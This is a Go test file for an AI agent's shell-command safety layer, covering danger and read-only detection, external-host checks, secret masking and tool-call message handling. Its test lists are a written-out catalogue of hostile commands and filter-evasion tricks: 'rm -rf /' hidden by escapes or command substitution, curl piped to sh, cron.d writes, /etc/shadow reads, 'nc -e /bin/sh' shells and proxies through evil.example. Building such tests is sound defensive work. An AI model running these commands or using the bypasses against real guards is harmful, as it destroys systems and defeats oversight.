package ai

import (
	"bufio"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
)

func TestB005DangerAlwaysAskUsesSudoShellBypasses(t *testing.T) {
	dangerCases := []string{
		// 1. 非引号反斜杠转义与空引号拼接
		`r\m -rf /opt/app`,
		`\rm -rf /`,
		`\sudo \rm -rf /`,
		`/bin/r\m -rf /opt/app`,
		`""rm -rf /opt/app`,
		`curl http://127.0.0.1/x | \sh`,
		`curl http://127.0.0.1/x | s''h`,
		`curl http://127.0.0.1/x | \sudo \bash`,
		// 2. 反引号与双引号内命令替换（含嵌套、case、伪算术展开、动态命令名、未闭合 fail-closed）
		`echo "$(rm -rf /)"`,
		"echo `rm -rf /`",
		"echo \"`rm -rf /`\"",
		"echo `echo \\`rm -rf /\\``",
		`echo "$(echo "$(rm -rf /)")"`,
		`echo "$(case x in a) rm -rf /;; esac)"`,
		`echo "$((rm -rf /); echo hi)"`,
		`$(echo rm) -rf /`,
		"`echo rm` -rf /",
		`A=$(date +%F) rm -rf /`,
		`echo "$(rm -rf /`,
		"echo `rm -rf /",
		`echo "$(echo x > /etc/cron.d/pwn)"`,
		// 3. 带参全局选项绕过子命令提取
		`docker --log-level info rm -f prod-db`,
		`docker -l info rm -f prod-db`,
		`docker -H tcp://127.0.0.1:2375 container rm -f prod-db`,
		`docker --context prod system prune -af`,
		`docker compose -f a.yml down -v`,
		`podman --root /tmp/r rm -f prod-db`,
		`systemctl -H localhost stop sshd`,
		`systemctl --host localhost reboot`,
		`yum -c /etc/yum.conf remove -y nginx`,
		`dnf --setopt tsflags=nodocs remove nginx`,
		`apt-get -o Dpkg::Options::=--force-confold purge nginx`,
		`apt -c /etc/apt/apt.conf remove nginx`,
		// 4. time 选项与 doas / command / nohup 包装器
		`time -p rm -rf /`,
		`time -p sudo rm -rf /`,
		`time -o /etc/cron.d/job ls`,
		`doas rm -rf /`,
		`doas -u root rm -rf /`,
		`command -p rm -rf /`,
		`nohup -- rm -rf /`,
		// 5. >| 与 >& file 及引号/反斜杠目标重定向
		`echo x >| /etc/cron.d/job`,
		`echo x >& /etc/cron.d/job`,
		`echo x >&/etc/cron.d/job`,
		`echo x > /etc/'cron.d'/job`,
		`echo x > /etc/\cron.d/job`,
		// 6. cp/mv/install/ln -t / --target-directory 与尾随选项，以及写文件选项
		`cp -t /etc/cron.d /tmp/job`,
		`cp -rt/etc/cron.d /tmp/job`,
		`cp --target-directory=/etc/cron.d /tmp/job`,
		`cp --target-directory /etc /tmp/hosts`,
		`mv -t /etc/systemd/system /tmp/a.service`,
		`install -t /etc/cron.d /tmp/job`,
		`ln -s -t /etc/cron.d /tmp/job`,
		`cp /tmp/job /etc/cron.d/job -f`,
		`sed -i 's/a/b/' /etc/hosts`,
		`curl -o /etc/cron.d/job http://127.0.0.1/x`,
		`sort -o /etc/hosts /tmp/hosts`,
		`awk 'BEGIN{system("rm -rf /")}'`,
		`awk 'BEGIN{print "x" > "/etc/cron.d/pwn"}'`,
		`awk 'BEGIN{print "rm -rf /" | "sh"}'`,
	}
	for _, cmd := range dangerCases {
		if r := Danger(cmd); r == "" {
			t.Errorf("B005 Danger 应拦截高危命令：%q", cmd)
		}
	}

	sudoCases := []string{
		`\sudo \rm -rf /`,
		`time -p sudo ls`,
		`doas ls`,
		`doas -u root ls`,
		`echo "$(sudo id)"`,
		"echo `sudo id`",
	}
	for _, cmd := range sudoCases {
		if !UsesSudo(cmd) {
			t.Errorf("B005 UsesSudo 应识别 root 前缀：%q", cmd)
		}
	}

	alwaysAskCases := []string{
		`cp -t /etc/cron.d /tmp/job`,
		`cp --target-directory=/etc /tmp/hosts`,
		`echo x >| /etc/cron.d/job`,
		`echo x >& /etc/cron.d/job`,
		`echo "$(bash /tmp/x.sh)"`,
		"echo `python3 -c 'print(1)'`",
		`doas -s`,
		`sed -i 's/a/b/' /etc/hosts`,
		`curl -o /etc/cron.d/job http://127.0.0.1/x`,
	}
	for _, cmd := range alwaysAskCases {
		if r := AlwaysAsk(cmd); r == "" {
			t.Errorf("B005 AlwaysAsk 应拦截：%q", cmd)
		}
	}

	// 验证无误杀：单引号内字面量、转义命令替换、安全 fd 重定向与普通文件写入
	safeCases := []string{
		`echo '$(rm -rf /)'`,
		"echo '`rm -rf /`'",
		`echo "\$(rm -rf /)"`,
		`echo "today is $(date +%F)"`,
		`echo "$((1 + 2))"`,
		`echo hi 2>&1`,
		`echo hi >&2`,
		`echo hi 2>&-`,
		`cp -t /tmp /opt/a.txt`,
		`sed -i 's/a/b/' /opt/app/conf.yml`,
		`awk '{print $1}' /etc/hosts`,
		`systemctl -H localhost status nginx`,
	}
	for _, cmd := range safeCases {
		if r := Danger(cmd); r != "" {
			t.Errorf("B005 不应误杀安全命令 %q -> %q", cmd, r)
		}
	}

	if got := CommandKind("docker --log-level info rm -f prod-db"); got != "docker rm" {
		t.Errorf("CommandKind(docker --log-level info rm) = %q, want %q", got, "docker rm")
	}
	if got := CommandKind("systemctl -H localhost stop sshd"); got != "systemctl stop" {
		t.Errorf("CommandKind(systemctl -H localhost stop sshd) = %q, want %q", got, "systemctl stop")
	}
}

func TestB020ReadOnlyAndCommandKindHardening(t *testing.T) {
	// 1. 应被 ReadOnly 与 checkOne 共同拒绝的命令执行/写文件绕过（不能被 CommandKind 当成只读跳过）
	writeOrExecBypasses := []string{
		`docker --log-level info run --rm -v /:/host alpine chroot /host sh`,
		`docker --log-level info container rm web`,
		`docker logs -tf nacos`,
		`docker compose -f docker-compose.yml logs -f`,
		`ip -4 netns exec ns1 rm -rf /`,
		`ip -b /tmp/cmds`,
		`unzip -d/tmp/evil /tmp/a.zip`,
		`nc -e/tmp/z 127.0.0.1 4444`,
		`nc -z -e /bin/sh 127.0.0.1 4444`,
		`curl -D /tmp/out http://127.0.0.1/`,
		`curl --dump-header=/tmp/out http://127.0.0.1/`,
		`curl -c /tmp/cookies http://127.0.0.1/`,
		`curl --trace /tmp/tr http://127.0.0.1/`,
		`curl --stderr /tmp/err http://127.0.0.1/`,
		`xxd /etc/hostname /tmp/out`,
		`echo hi | uniq - /tmp/out`,
		`date -us20200101`,
		`openssl s_client -sess_out /tmp/out -connect 127.0.0.1:443`,
		`openssl s_client -keylogfile /tmp/keys -connect 127.0.0.1:443`,
		`openssl x509 -engine evil`,
		`nginx -t -e /tmp/err`,
		`nginx -t -g 'load_module /tmp/x.so;'`,
	}
	for _, cmd := range writeOrExecBypasses {
		if err := ReadOnly(cmd); err == nil {
			t.Errorf("B020 ReadOnly 应拒绝：%q", cmd)
		}
		if kind := CommandKind(cmd); kind == "其他命令" {
			t.Errorf("B020 CommandKind 不应将非只读命令误跳过为「其他命令」：%q", cmd)
		}
	}

	// 2. 敏感路径混淆与无词边界 2>/dev/null 绕过
	sensitiveAndRedirBypasses := []string{
		`cat /etc//shadow`,
		`cat /etc/'sha'dow`,
		`cat /etc/\shadow`,
		`cat /opt/../etc/shadow`,
		`cat /etc//'sha'do*`,
		`echo pwned 2>/dev/null_evil`,
		`echo pwned 12>/dev/null`,
	}
	for _, cmd := range sensitiveAndRedirBypasses {
		if err := ReadOnly(cmd); err == nil {
			t.Errorf("B020 ReadOnly 应拒绝敏感路径或重定向绕过：%q", cmd)
		}
	}

	// 3. 合法只读命令保持放行
	validReadOnly := []string{
		`ip -br a`,
		`ip -4 -br addr`,
		`ip -s link`,
		`unzip -l /tmp/a.zip`,
		`nc -zv 127.0.0.1 3306`,
		`date -Iseconds`,
		`date -u +%F`,
		`xxd -l 32 /etc/hostname`,
		`echo hi | uniq -c`,
		`nginx -t`,
		`openssl version`,
		`docker --log-level info ps`,
		`docker compose -f docker-compose.yml ps`,
		`systemctl --type service list-units`,
		`ls -la /opt/ferry-software 2>/dev/null`,
	}
	for _, cmd := range validReadOnly {
		if err := ReadOnly(cmd); err != nil {
			t.Errorf("B020 合法只读命令应放行 %q：%v", cmd, err)
		}
	}
}

func TestB010ExternalHostNumericIPAndProxyFlags(t *testing.T) {
	externalCases := []string{
		`nc -z 2852039166 80`,
		`nc -z -w 3 2852039166 80`,
		`nc -x 8.8.8.8:1080 -z 127.0.0.1 80`,
		`ping -c 1 3627734785`,
		`ping -c 1 025177524776`,
		`ping -c 1 0xa9fea9fe`,
		`ping -c 1 0251.0376.0251.0376`,
		`ping -c 1 169.254.43518`,
		`ssh -l root 134744072`,
		`ssh -p 2222 root@2852039166 id`,
		`scp 134744072:/tmp/a /tmp/b`,
		`curl -s http://[::ffff:169.254.169.254]/latest/meta-data/`,
		`curl -s http://[::ffff:a9fe:a9fe]/`,
		`curl -s http://[fe80::1%25eth0]/`,
		`ping6 fe80::1%eth0`,
		`curl -s --resolve=localhost:80:[2001:4860:4860::8888] http://localhost/`,
		`curl -s --resolve=localhost:80:2852039166 http://localhost/`,
		`curl -s --resolve=localhost:80:[::ffff:a9fe:a9fe] http://localhost/`,
		`curl -s --socks5=8.8.8.8:1080 http://127.0.0.1/`,
		`curl -s --socks5 8.8.8.8:1080 http://127.0.0.1/`,
		`curl -s --socks4=8.8.8.8:1080 http://127.0.0.1/`,
		`curl -s --socks4a=evil.example:1080 http://127.0.0.1/`,
		`curl -s --socks5-hostname=evil.example:1080 http://127.0.0.1/`,
		`curl -sxhttp://evil.example:8080 http://127.0.0.1/`,
		`curl -sx http://evil.example:8080 http://127.0.0.1/`,
		`wget -e http_proxy=http://evil.example:8080 http://127.0.0.1/`,
		`wget --execute=https_proxy=http://evil.example:8080 http://127.0.0.1/`,
		`wget -qehttp_proxy=http://evil.example:8080 http://127.0.0.1/`,
		`http_proxy=http://evil.example:8080 curl http://127.0.0.1/`,
		`env ALL_PROXY=socks5://8.8.8.8:1080 curl http://127.0.0.1/`,
		`export HTTPS_PROXY=http://evil.example:8080; curl http://127.0.0.1/`,
		`echo "$(curl -s http://169.254.169.254/)"`,
	}
	for _, cmd := range externalCases {
		h := ExternalHost(cmd)
		if h == "" {
			t.Errorf("B010 ExternalHost 应检出外部/元数据地址：%q", cmd)
		}
		if why := AlwaysAsk(cmd); !strings.Contains(why, "访问外部地址") {
			t.Errorf("B010 AlwaysAsk 应报告访问外部地址 %q -> %q", cmd, why)
		}
	}

	localCases := []string{
		`nc -z 127.0.0.1 3306`,
		`nc -z -w 3 10.0.0.2 80`,
		`ping -c 1 192.168.1.1`,
		`ssh -l root 10.0.0.5 ls`,
		`curl -s http://[::ffff:127.0.0.1]/`,
		`curl -s http://[::1]:8080/`,
		`curl -s --noproxy example.com http://127.0.0.1/`,
		`http_proxy=http://127.0.0.1:7890 curl http://127.0.0.1/`,
		`wget -q -O /tmp/out http://127.0.0.1/`,
	}
	for _, cmd := range localCases {
		if h := ExternalHost(cmd); h != "" {
			t.Errorf("B010 本地/内网命令不应误判为外网 %q -> %q", cmd, h)
		}
	}
}

func TestB013MaskSecretsJSONQuoteParityAndPreClip(t *testing.T) {
	convID := "conv-b013-secrets"
	SetSecret(convID, "cn", "测试密码")
	SetSecret(convID, "slash", "p@ss/1234")
	SetSecret(convID, "emoji", "🔑密码123")
	defer ForgetSecrets(convID)

	// 1. Clip 截断造成引号奇偶反转的坏 JSON（前半段偶数引号、后半段从字符串内部开始）
	clipped := `{"a":"1","b":"2` + "\n…（中间省略 120 字节）…\n" + `","pw":"\u6d4b\u8bd5\u5bc6\u7801","s":"p@ss\/1234`
	got := MaskSecretsJSON(convID, clipped)
	for _, leak := range []string{`\u6d4b`, `\u8bd5`, `测试密码`, `p@ss`, `1234`} {
		if strings.Contains(got, leak) {
			t.Fatalf("B013 Clip 引号奇偶错位漏遮 %q：%s", leak, got)
		}
	}

	// 2. 正文/思考文本中出现单个未配对引号后跟 JSON 转义秘密，且非敏感转义应原样保留
	unmatched := `他说 " 别忘了\n换行 {"pw":"\u6d4b\u8bd5\u5bc6\u7801","other":"p@ss\/1234","em":"\uD83D\uDD11\u5bc6\u7801123"}`
	got2 := MaskSecretsJSON(convID, unmatched)
	for _, leak := range []string{`\u6d4b`, `p@ss`, `\uD83D`, `密码`} {
		if strings.Contains(got2, leak) {
			t.Fatalf("B013 未配对引号后转义秘密漏遮 %q：%s", leak, got2)
		}
	}
	if !strings.Contains(got2, `别忘了\n换行`) {
		t.Fatalf("B013 非敏感转义不应被破坏：%s", got2)
	}

	// 3. 双重转义截断 JSON
	doubleEsc := `{"arguments":"{\"pw\":\"\\u6d4b\\u8bd5\\u5bc6\\u7801`
	got3 := MaskSecretsJSON(convID, doubleEsc)
	if strings.Contains(got3, `6d4b`) || strings.Contains(got3, `7801`) {
		t.Fatalf("B013 双重转义截断 JSON 漏遮：%s", got3)
	}

	// 4. OpenAI 坏 JSON 超过 200 字节且秘密恰好横跨 Clip 边界：Clip 前已脱敏，不得泄露半截秘密
	brokenArgs := `{"pad":"` + strings.Repeat("x", 72) + `","pw":"\u6d4b\u8bd5\u5bc6\u7801","tail":"` + strings.Repeat("y", 180)
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		resp := map[string]any{
			"choices": []any{map[string]any{
				"finish_reason": "tool_calls",
				"message": map[string]any{
					"role":    "assistant",
					"content": "",
					"tool_calls": []any{map[string]any{
						"id":   "c1",
						"type": "function",
						"function": map[string]any{
							"name":      "run_command",
							"arguments": brokenArgs,
						},
					}},
				},
			}},
		}
		_ = json.NewEncoder(w).Encode(resp)
	}))
	defer srv.Close()
	p, err := NewProvider(Config{Provider: OpenAI, BaseURL: srv.URL, Model: "m", APIKey: "k"})
	if err != nil {
		t.Fatal(err)
	}
	msg, err := p.Step(withConvID(context.Background(), convID), "sys", []Message{{Role: "user", Text: "hi"}}, nil)
	if err != nil {
		t.Fatal(err)
	}
	if len(msg.Calls) != 1 || msg.Calls[0].ParseError == "" {
		t.Fatalf("应返回 ParseError：%+v", msg.Calls)
	}
	for _, halfLeak := range []string{`6d4b`, `8bd5`, `5bc6`, `7801`, `测试`, `密码`} {
		if strings.Contains(msg.Calls[0].ParseError, halfLeak) {
			t.Fatalf("B013 Clip 前未脱敏导致半截秘密泄露 %q：%s", halfLeak, msg.Calls[0].ParseError)
		}
	}
}

func TestB014AnthropicRoleAlternationAndObjectToolInput(t *testing.T) {
	// 场景 A：仅含思考块的 assistant 在压缩或清空 Raw 后不得被静默丢弃产生连续 user 消息
	thinkingOnlyRaw := json.RawMessage(`{"id":"m1","type":"message","role":"assistant","model":"claude-a","stop_reason":"end_turn","content":[{"type":"thinking","thinking":"hmm","signature":"sig"}]}`)
	msgs := []Message{
		{Role: "user", Text: "第一句"},
		{Role: "assistant", Text: "", Raw: thinkingOnlyRaw, Provider: Anthropic, Model: "claude-a"},
		{Role: "user", Text: "第二句"},
		{Role: "assistant", Text: "正常回答"},
		{Role: "user", Text: "第三句"},
	}
	// 1. 经过 compactForModel 后传给 anthropicMessages
	compacted := compactForModel(msgs)
	antMsgs := anthropicMessages(compacted, "claude-a", true)
	if len(antMsgs) != 5 {
		t.Fatalf("B014 压缩后不应丢失空正文助手轮次：got %d want 5", len(antMsgs))
	}
	for i := 1; i < len(antMsgs); i++ {
		if antMsgs[i].Role == antMsgs[i-1].Role {
			t.Fatalf("B014 出现连续相同角色 %q（index %d）", antMsgs[i].Role, i)
		}
	}

	// 2. 直接传 Raw=nil、Text=""、Calls=nil（例如思考命中秘密被清空或切换模型）
	rawCleared := []Message{
		{Role: "user", Text: "问 1"},
		{Role: "assistant", Text: "", Raw: nil, Provider: Anthropic, Model: "claude-a"},
		{Role: "user", Text: "问 2"},
	}
	antCleared := anthropicMessages(rawCleared, "claude-b", true)
	if len(antCleared) != 3 || antCleared[1].Role != "assistant" || len(antCleared[1].Content) != 1 {
		t.Fatalf("B014 Raw 清空后应补占位文本块保持角色交替：%+v", antCleared)
	}

	// 3. tool-only assistant turn（无正文但有 Calls）保持干净，不额外插入占位文本
	toolOnly := []Message{
		{Role: "user", Text: "查磁盘"},
		{Role: "assistant", Text: "", Calls: []ToolCall{{ID: "t1", Name: "df", Input: json.RawMessage(`{"h":true}`)}}},
		{Role: "tool", CallID: "t1", Text: "ok"},
		{Role: "user", Text: "继续"},
	}
	antTool := anthropicMessages(toolOnly, "claude-a", true)
	// tool_result 与紧随的 user("继续") 合并为一条 user 消息，严格交替 user -> assistant -> user
	if len(antTool) != 3 {
		t.Fatalf("B014 tool_result 与相邻 user 应合并保持角色交替：got %d want 3", len(antTool))
	}
	if len(antTool[1].Content) != 1 {
		t.Fatalf("B014 纯工具调用助手轮次不应插入多余文本块：got %d blocks", len(antTool[1].Content))
	}
	if len(antTool[2].Content) != 2 {
		t.Fatalf("B014 合并后的 user 消息应包含 tool_result 与 text：got %d blocks", len(antTool[2].Content))
	}

	// 场景 B1：parseOpenAIToolCall 必须拒绝非 JSON 对象（[]、null、数字、字符串、布尔）
	for _, nonObj := range []string{"[]", "null", "123", `"str"`, "true"} {
		tc := parseOpenAIToolCall("c1", "cmd", nonObj, false)
		if tc.ParseError == "" || string(tc.Input) != "{}" {
			t.Fatalf("B014 parseOpenAIToolCall(%s) 应报 ParseError 并回退 {}：got err=%q input=%s", nonObj, tc.ParseError, string(tc.Input))
		}
	}

	// 场景 B2：历史中已存在的非对象 tool_call.Input 切到 Anthropic 时必须兜底为 JSON 对象 {}
	legacyBad := []Message{
		{Role: "user", Text: "hi"},
		{Role: "assistant", Provider: OpenAI, Calls: []ToolCall{
			{ID: "c_arr", Name: "t", Input: json.RawMessage(`[]`)},
			{ID: "c_null", Name: "t", Input: json.RawMessage(`null`)},
			{ID: "c_num", Name: "t", Input: json.RawMessage(`42`)},
			{ID: "c_bad", Name: "t", Input: json.RawMessage(`{bad`)},
		}},
		{Role: "tool", CallID: "c_arr", Text: "err", IsError: true},
	}
	antLegacy := anthropicMessages(legacyBad, "claude-opus-5-5", true)
	rawJSON, err := json.Marshal(antLegacy[1])
	if err != nil {
		t.Fatal(err)
	}
	var parsed struct {
		Content []struct {
			Type  string          `json:"type"`
			ID    string          `json:"id"`
			Input json.RawMessage `json:"input"`
		} `json:"content"`
	}
	if err := json.Unmarshal(rawJSON, &parsed); err != nil {
		t.Fatal(err)
	}
	if len(parsed.Content) != 4 {
		t.Fatalf("want 4 tool_use blocks, got %d", len(parsed.Content))
	}
	for _, blk := range parsed.Content {
		if blk.Type != "tool_use" || !isJSONObject(blk.Input) {
			t.Fatalf("B014 tool_use %s input 必须为合法 JSON 对象，实际：%s", blk.ID, string(blk.Input))
		}
	}
}

func TestR07AnthropicBadToolInputClearsRawAndRebuildsForSameModel(t *testing.T) {
	const sameModel = "claude-sonnet-4-5"

	type streamCase struct {
		name         string
		events       []string
		wantParseErr bool
	}
	cases := []streamCase{
		{
			name: "non_object_array_input",
			events: []string{
				`{"type":"message_start","message":{"id":"msg_1","type":"message","role":"assistant","model":"` + sameModel + `","content":[],"stop_reason":null,"stop_sequence":null,"usage":{"input_tokens":10,"output_tokens":0}}}`,
				`{"type":"content_block_start","index":0,"content_block":{"type":"tool_use","id":"toolu_arr","name":"run_command","input":[]}}`,
				`{"type":"content_block_stop","index":0}`,
				`{"type":"message_delta","delta":{"stop_reason":"tool_use","stop_sequence":null},"usage":{"output_tokens":5}}`,
				`{"type":"message_stop"}`,
			},
			wantParseErr: true,
		},
		{
			name: "non_object_null_input",
			events: []string{
				`{"type":"message_start","message":{"id":"msg_2","type":"message","role":"assistant","model":"` + sameModel + `","content":[],"stop_reason":null,"stop_sequence":null,"usage":{"input_tokens":10,"output_tokens":0}}}`,
				`{"type":"content_block_start","index":0,"content_block":{"type":"tool_use","id":"toolu_null","name":"run_command","input":null}}`,
				`{"type":"content_block_stop","index":0}`,
				`{"type":"message_delta","delta":{"stop_reason":"tool_use","stop_sequence":null},"usage":{"output_tokens":5}}`,
				`{"type":"message_stop"}`,
			},
			wantParseErr: true,
		},
		{
			name: "non_object_scalar_input",
			events: []string{
				`{"type":"message_start","message":{"id":"msg_3","type":"message","role":"assistant","model":"` + sameModel + `","content":[],"stop_reason":null,"stop_sequence":null,"usage":{"input_tokens":10,"output_tokens":0}}}`,
				`{"type":"content_block_start","index":0,"content_block":{"type":"tool_use","id":"toolu_str","name":"run_command","input":"ls"}}`,
				`{"type":"content_block_stop","index":0}`,
				`{"type":"message_delta","delta":{"stop_reason":"tool_use","stop_sequence":null},"usage":{"output_tokens":5}}`,
				`{"type":"message_stop"}`,
			},
			wantParseErr: true,
		},
		{
			name: "max_tokens_truncated_tool_call",
			events: []string{
				`{"type":"message_start","message":{"id":"msg_4","type":"message","role":"assistant","model":"` + sameModel + `","content":[],"stop_reason":null,"stop_sequence":null,"usage":{"input_tokens":10,"output_tokens":0}}}`,
				`{"type":"content_block_start","index":0,"content_block":{"type":"tool_use","id":"toolu_trunc","name":"run_command","input":{}}}`,
				`{"type":"content_block_delta","index":0,"delta":{"type":"input_json_delta","partial_json":"{\"command\":\"echo 1\"}"}}`,
				`{"type":"content_block_stop","index":0}`,
				`{"type":"message_delta","delta":{"stop_reason":"max_tokens","stop_sequence":null},"usage":{"output_tokens":50}}`,
				`{"type":"message_stop"}`,
			},
			wantParseErr: true,
		},
		{
			name: "malformed_partial_json_input_on_max_tokens",
			events: []string{
				`{"type":"message_start","message":{"id":"msg_5","type":"message","role":"assistant","model":"` + sameModel + `","content":[],"stop_reason":null,"stop_sequence":null,"usage":{"input_tokens":10,"output_tokens":0}}}`,
				`{"type":"content_block_start","index":0,"content_block":{"type":"tool_use","id":"toolu_badjson","name":"run_command","input":{}}}`,
				`{"type":"content_block_delta","index":0,"delta":{"type":"input_json_delta","partial_json":"{\"command\":\"unterminated"}}`,
				`{"type":"content_block_stop","index":0}`,
				`{"type":"message_delta","delta":{"stop_reason":"max_tokens","stop_sequence":null},"usage":{"output_tokens":50}}`,
				`{"type":"message_stop"}`,
			},
			wantParseErr: true,
		},
	}

	assertRetryRequestValid := func(t *testing.T, assistantMsg Message) {
		t.Helper()
		history := []Message{
			{Role: "user", Text: "check disk"},
			assistantMsg,
			{Role: "tool", CallID: assistantMsg.Calls[0].ID, Text: assistantMsg.Calls[0].ParseError, IsError: true},
		}
		params := anthropicMessages(history, sameModel, true)
		if len(params) != 3 {
			t.Fatalf("expected 3 messages (user/assistant/user), got %d", len(params))
		}
		rawReq, err := json.Marshal(params[1])
		if err != nil {
			t.Fatalf("marshal rebuilt assistant message failed: %v", err)
		}
		var parsed struct {
			Content []struct {
				Type  string          `json:"type"`
				ID    string          `json:"id"`
				Input json.RawMessage `json:"input"`
			} `json:"content"`
		}
		if err := json.Unmarshal(rawReq, &parsed); err != nil {
			t.Fatalf("unmarshal assistant message failed: %v", err)
		}
		foundTool := false
		for _, blk := range parsed.Content {
			if blk.Type == "tool_use" {
				foundTool = true
				if !isJSONObject(blk.Input) {
					t.Fatalf("R07 same-model retry serialized non-object tool_use.input: %s (full=%s)", string(blk.Input), string(rawReq))
				}
			}
		}
		if !foundTool {
			t.Fatalf("expected tool_use block in assistant message: %s", string(rawReq))
		}
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				w.Header().Set("Content-Type", "text/event-stream")
				for _, ev := range tc.events {
					_, _ = fmt.Fprintf(w, "event: message\ndata: %s\n\n", ev)
				}
			}))
			defer srv.Close()

			p, err := NewProvider(Config{Provider: Anthropic, BaseURL: srv.URL, Model: sameModel, APIKey: "sk-ant-test"})
			if err != nil {
				t.Fatal(err)
			}
			msg, err := p.Step(context.Background(), "sys", []Message{{Role: "user", Text: "check disk"}}, nil)
			if err != nil {
				// 若 SDK 的 Accumulate 本身拒绝非法 partial_json，则跳过流式断言并验证防御路径
				if tc.name == "malformed_partial_json_input_on_max_tokens" {
					t.Logf("SDK Accumulate rejected malformed partial_json directly: %v", err)
					return
				}
				t.Fatalf("Step failed unexpectedly: %v", err)
			}
			if len(msg.Calls) != 1 {
				t.Fatalf("expected 1 tool call, got %+v", msg.Calls)
			}
			if tc.wantParseErr && msg.Calls[0].ParseError == "" {
				t.Fatalf("expected non-empty ParseError, got %+v", msg.Calls[0])
			}
			if len(msg.Raw) != 0 {
				t.Fatalf("R07 malformed/non-object/truncated tool_use must clear out.Raw, got %s", string(msg.Raw))
			}
			assertRetryRequestValid(t, msg)
		})
	}

	// 纵深防御：即使历史消息里残留了未清空的 m.Raw（含非对象 input 或 ParseError != ""），
	// 同模型 anthropicMessages 仍必须跳过 bm.ToParam()，序列化出合法对象 {}。
	t.Run("defense_in_depth_skips_bm_ToParam_on_persisted_bad_raw", func(t *testing.T) {
		badRawCases := []Message{
			{
				Role:     "assistant",
				Provider: Anthropic,
				Model:    sameModel,
				Raw:      json.RawMessage(`{"id":"m1","type":"message","role":"assistant","model":"` + sameModel + `","stop_reason":"tool_use","content":[{"type":"tool_use","id":"t1","name":"run_command","input":[]}]}`),
				Calls:    []ToolCall{{ID: "t1", Name: "run_command", Input: json.RawMessage(`{}`)}},
			},
			{
				Role:     "assistant",
				Provider: Anthropic,
				Model:    sameModel,
				Raw:      json.RawMessage(`{"id":"m2","type":"message","role":"assistant","model":"` + sameModel + `","stop_reason":"tool_use","content":[{"type":"tool_use","id":"t2","name":"run_command","input":null}]}`),
				Calls:    []ToolCall{{ID: "t2", Name: "run_command", Input: json.RawMessage(`{}`)}},
			},
			{
				Role:     "assistant",
				Provider: Anthropic,
				Model:    sameModel,
				Raw:      json.RawMessage(`{"id":"m3","type":"message","role":"assistant","model":"` + sameModel + `","stop_reason":"max_tokens","content":[{"type":"tool_use","id":"t3","name":"run_command","input":{"a":1}}]}`),
				Calls:    []ToolCall{{ID: "t3", Name: "run_command", Input: json.RawMessage(`{}`), ParseError: "truncated"}},
			},
		}
		for _, m := range badRawCases {
			assertRetryRequestValid(t, m)
		}
	})

	// 确认正常合法 tool_use + thinking 仍保留 Raw 并经 bm.ToParam() 透传思考块
	t.Run("valid_tool_use_preserves_raw_and_thinking", func(t *testing.T) {
		validRaw := json.RawMessage(`{"id":"m_ok","type":"message","role":"assistant","model":"` + sameModel + `","stop_reason":"tool_use","content":[{"type":"thinking","thinking":"let me check","signature":"sig1"},{"type":"tool_use","id":"t_ok","name":"run_command","input":{"command":"df -h"}}]}`)
		history := []Message{
			{Role: "user", Text: "check disk"},
			{
				Role:     "assistant",
				Provider: Anthropic,
				Model:    sameModel,
				Raw:      validRaw,
				Calls:    []ToolCall{{ID: "t_ok", Name: "run_command", Input: json.RawMessage(`{"command":"df -h"}`)}},
			},
			{Role: "tool", CallID: "t_ok", Text: "ok"},
		}
		params := anthropicMessages(history, sameModel, true)
		rawReq, err := json.Marshal(params[1])
		if err != nil {
			t.Fatal(err)
		}
		if !strings.Contains(string(rawReq), `"type":"thinking"`) || !strings.Contains(string(rawReq), `"command":"df -h"`) {
			t.Fatalf("合法响应应保留 thinking 与 tool_use.input：%s", string(rawReq))
		}
	})
}

func TestB015OpenAIStreamMissingAndCollidingToolCallIndex(t *testing.T) {
	cases := []struct {
		name   string
		events []string
		want   []struct{ id, name, args string }
	}{
		{
			name: "missing_index_same_chunk",
			events: []string{
				`{"choices":[{"delta":{"tool_calls":[{"id":"call_1","type":"function","function":{"name":"df","arguments":"{\"a\":1}"}},{"id":"call_2","type":"function","function":{"name":"free","arguments":"{\"b\":2}"}}]}}]}`,
				`{"choices":[{"delta":{},"finish_reason":"tool_calls"}]}`,
			},
			want: []struct{ id, name, args string }{
				{"call_1", "df", `{"a":1}`},
				{"call_2", "free", `{"b":2}`},
			},
		},
		{
			name: "missing_index_multi_chunk_with_followup_deltas",
			events: []string{
				`{"choices":[{"delta":{"tool_calls":[{"id":"call_1","function":{"name":"cmd","arguments":"{\"command\":"}}]}}]}`,
				`{"choices":[{"delta":{"tool_calls":[{"function":{"arguments":"\"df -h\"}"}}]}}]}`,
				`{"choices":[{"delta":{"tool_calls":[{"id":"call_2","function":{"name":"cmd","arguments":"{\"command\":"}}]}}]}`,
				`{"choices":[{"delta":{"tool_calls":[{"function":{"arguments":"\"uptime\"}"}}]}}]}`,
				`{"choices":[{"delta":{},"finish_reason":"tool_calls"}]}`,
			},
			want: []struct{ id, name, args string }{
				{"call_1", "cmd", `{"command":"df -h"}`},
				{"call_2", "cmd", `{"command":"uptime"}`},
			},
		},
		{
			name: "duplicate_index_zero_different_ids",
			events: []string{
				`{"choices":[{"delta":{"tool_calls":[{"index":0,"id":"call_1","function":{"name":"a","arguments":"{\"k\":"}}]}}]}`,
				`{"choices":[{"delta":{"tool_calls":[{"index":0,"function":{"arguments":"\"v1\"}"}}]}}]}`,
				`{"choices":[{"delta":{"tool_calls":[{"index":0,"id":"call_2","function":{"name":"b","arguments":"{\"k\":"}}]}}]}`,
				`{"choices":[{"delta":{"tool_calls":[{"index":0,"function":{"arguments":"\"v2\"}"}}]}}]}`,
				`{"choices":[{"delta":{},"finish_reason":"tool_calls"}]}`,
			},
			want: []struct{ id, name, args string }{
				{"call_1", "a", `{"k":"v1"}`},
				{"call_2", "b", `{"k":"v2"}`},
			},
		},
		{
			name: "missing_index_repeated_same_id",
			events: []string{
				`{"choices":[{"delta":{"tool_calls":[{"id":"call_1","function":{"name":"a","arguments":"{\"x\":"}}]}}]}`,
				`{"choices":[{"delta":{"tool_calls":[{"id":"call_1","function":{"arguments":"10}"}}]}}]}`,
				`{"choices":[{"delta":{},"finish_reason":"tool_calls"}]}`,
			},
			want: []struct{ id, name, args string }{
				{"call_1", "a", `{"x":10}`},
			},
		},
		{
			name: "missing_index_and_missing_id_sequential",
			events: []string{
				`{"choices":[{"delta":{"tool_calls":[{"function":{"name":"a","arguments":"{\"x\":1}"}}]}}]}`,
